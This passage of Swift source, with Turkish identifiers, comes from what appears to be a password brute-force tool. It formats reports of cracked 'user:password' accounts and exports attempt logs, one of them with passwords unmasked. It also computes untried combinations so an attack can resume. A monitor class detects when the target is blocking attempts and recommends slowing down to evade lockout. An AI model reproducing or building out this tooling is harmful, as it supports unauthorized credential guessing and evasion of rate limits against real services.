            satirlar.append("\(l.kullanici),\(sifreMaskele(l.sifre)),\(proxyMetin),\(turMetin),\(guvenliDetay)")
        }
        return satirlar.joined(separator: "\n")
    }

    func bulunanlariMaskeliMetneDonustur(hedef: String, protokol: BruteProtokol) -> String {
        var satirlar = [
            "# Brute-force sonuç raporu (MASKELENMİŞ — şifreler kısmen gizlendi)",
            "# Hedef: \(hedef) — Protokol: \(protokol.rawValue)",
            "# Oluşturulma: \(Stamp.now())",
            "# Toplam deneme: \(denenen)/\(toplam)",
            ""
        ]
        if bulunanlar.isEmpty {
            satirlar.append("Bulunan hesap yok.")
        } else {
            satirlar.append("Bulunan hesaplar:")
            for b in bulunanlar {
                let parcalar = b.split(separator: ":", maxSplits: 1)
                if parcalar.count == 2 {
                    satirlar.append("  - \(parcalar[0]):\(sifreMaskele(String(parcalar[1])))")
                } else {
                    satirlar.append("  - \(b)")
                }
            }
        }
        return satirlar.joined(separator: "\n")
    }

    func loguJSONDonustur() -> String {
        struct Satir: Codable {
            let kullanici: String
            let sifre: String
            let proxy: String?
            let sonuc: String
            let detay: String
        }
        let satirlar = loglar.map { l -> Satir in
            let s: String
            switch l.tur {
            case .basarili: s = "basarili"
            case .hatali: s = "hatali"
            case .hata: s = "hata"
            case .zamanAsimi: s = "zaman_asimi"
            }
            return Satir(kullanici: l.kullanici, sifre: l.sifre, proxy: l.proxy, sonuc: s, detay: l.detay)
        }
        let kodlayici = JSONEncoder()
        kodlayici.outputFormatting = [.prettyPrinted, .sortedKeys]
        guard let veri = try? kodlayici.encode(satirlar), let metin = String(data: veri, encoding: .utf8) else { return "[]" }
        return metin
    }

    // YENİ: CSV/JSON'a ek olarak, insan gözüyle okunması daha kolay,
    // paylaşılabilir bir Markdown rapor üretir.
    func markdownRaporuOlustur(hedef: String, protokol: BruteProtokol, port: Int) -> String {
        var satirlar: [String] = []
        satirlar.append("# Brute-Force Tarama Raporu")
        satirlar.append("")
        satirlar.append("- **Hedef:** \(hedef):\(port)")
        satirlar.append("- **Protokol:** \(protokol.rawValue)")
        satirlar.append("- **Oluşturulma:** \(Stamp.now())")
        satirlar.append("- **Durum:** \(durum)")
        satirlar.append("- **Toplam deneme:** \(denenen)/\(toplam)")
        satirlar.append("")
        satirlar.append("## Bulunan Hesaplar")
        if bulunanlar.isEmpty {
            satirlar.append("_Bulunan hesap yok._")
        } else {
            for b in bulunanlar { satirlar.append("- `\(b)`") }
        }
        satirlar.append("")

        let supheliler = supheliKilitliKullanicilar()
        if !supheliler.isEmpty {
            satirlar.append("## ⚠️ Muhtemelen Kilitli/Hatalı Kullanıcılar")
            satirlar.append("Bu kullanıcılar neredeyse hiç başarılı olmayan, çoğunlukla hata/zaman aşımı alan hesaplar:")
            for s in supheliler { satirlar.append("- `\(s)`") }
            satirlar.append("")
        }

        satirlar.append("## Kullanıcı Bazlı Özet")
        satirlar.append("")
        satirlar.append("| Kullanıcı | Denenen | Hata Oranı | Bulundu mu |")
        satirlar.append("|---|---|---|---|")
        for ist in kullaniciIstatistikleri() {
            let yuzde = Int(ist.hataOrani * 100)
            let bulunduIsaret = ist.bulunduMu ? "✅" : "—"
            satirlar.append("| \(ist.kullanici) | \(ist.denenenSifreSayisi) | %\(yuzde) | \(bulunduIsaret) |")
        }

        if let uyari = uyari {
            satirlar.append("")
            satirlar.append("## Uyarılar")
            satirlar.append(uyari)
        }

        return satirlar.joined(separator: "\n")
    }

    func metniGeciciDosyayaYaz(_ icerik: String, dosyaAdi: String) -> URL? {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent(dosyaAdi)
        do {
            try icerik.write(to: url, atomically: true, encoding: .utf8)
            return url
        } catch {
            return nil
        }
    }

    func kalanKombinasyonlar(kullanicilar: [String], sifreler: [String]) -> (kullanicilar: [String], sifreler: [String]) {
        guard denenen > 0, denenen < toplam else { return (kullanicilar, sifreler) }
        let denenmisKullanicilar = Set(loglar.map { $0.kullanici })
        let kalanKullanicilar = kullanicilar.filter { !denenmisKullanicilar.contains($0) || !tamamenDenendiMi($0, sifreler: sifreler) }
        return (kalanKullanicilar.isEmpty ? kullanicilar : kalanKullanicilar, sifreler)
    }

    private func tamamenDenendiMi(_ kullanici: String, sifreler: [String]) -> Bool {
        let buKullanicininDenemeleri = Set(loglar.filter { $0.kullanici == kullanici }.map { $0.sifre })
        return Set(sifreler).isSubset(of: buKullanicininDenemeleri)
    }
}

@MainActor
final class BruteIzleyici: ObservableObject {
    @Published private(set) var sonUyari: String? = nil
    @Published private(set) var saniyedeDeneme: Double = 0
    @Published private(set) var engellenmeSeviyesi: Int = 0

    private var iptal: AnyCancellable?
    private var sonDenenenSayisi = 0
    private var sonOlcumZamani = Date()

    func izlemeyeBasla(_ motor: BruteMotor) {
        sıfirla()
        iptal = motor.$loglar
            .receive(on: DispatchQueue.main)
            .sink { [weak self] loglar in
                self?.analizEt(loglar)
            }
    }

    func izlemeyiDurdur() {
        iptal?.cancel()
        iptal = nil
        sıfirla()
    }

    private func sıfirla() {
        sonUyari = nil
        saniyedeDeneme = 0
        engellenmeSeviyesi = 0
        sonDenenenSayisi = 0
        sonOlcumZamani = Date()
    }

    private func analizEt(_ loglar: [BruteLogSatiri]) {
        let simdi = Date()
        let gecenSure = simdi.timeIntervalSince(sonOlcumZamani)
        if gecenSure > 0.4 {
            let delta = max(0, loglar.count - sonDenenenSayisi)
            saniyedeDeneme = Double(delta) / gecenSure
            sonDenenenSayisi = loglar.count
            sonOlcumZamani = simdi
        }

        let pencere = loglar.suffix(15)
        guard pencere.count >= 8 else { return }
        let hataSayisi = pencere.filter { $0.tur == .hata || $0.tur == .zamanAsimi }.count
        let oran = Double(hataSayisi) / Double(pencere.count)

        if oran >= 0.7 {
            engellenmeSeviyesi = 2
            sonUyari = "Son denemelerin çoğu hata/zaman aşımı veriyor — hedef muhtemelen engelliyor. Durdur veya hızı düşür."
        } else if oran >= 0.4 {
            engellenmeSeviyesi = 1
            sonUyari = "Hata oranı artıyor. Bir kademe yavaşlatmanı öneririm."
        } else {
            engellenmeSeviyesi = 0
            sonUyari = nil
        }
    }

    func kalanSureTahmini(denenen: Int, toplam: Int) -> String {
        guard saniyedeDeneme > 0, toplam > denenen else { return "—" }
        return BruteSureBicimi.okunabilir(Double(toplam - denenen) / saniyedeDeneme)
    }
}
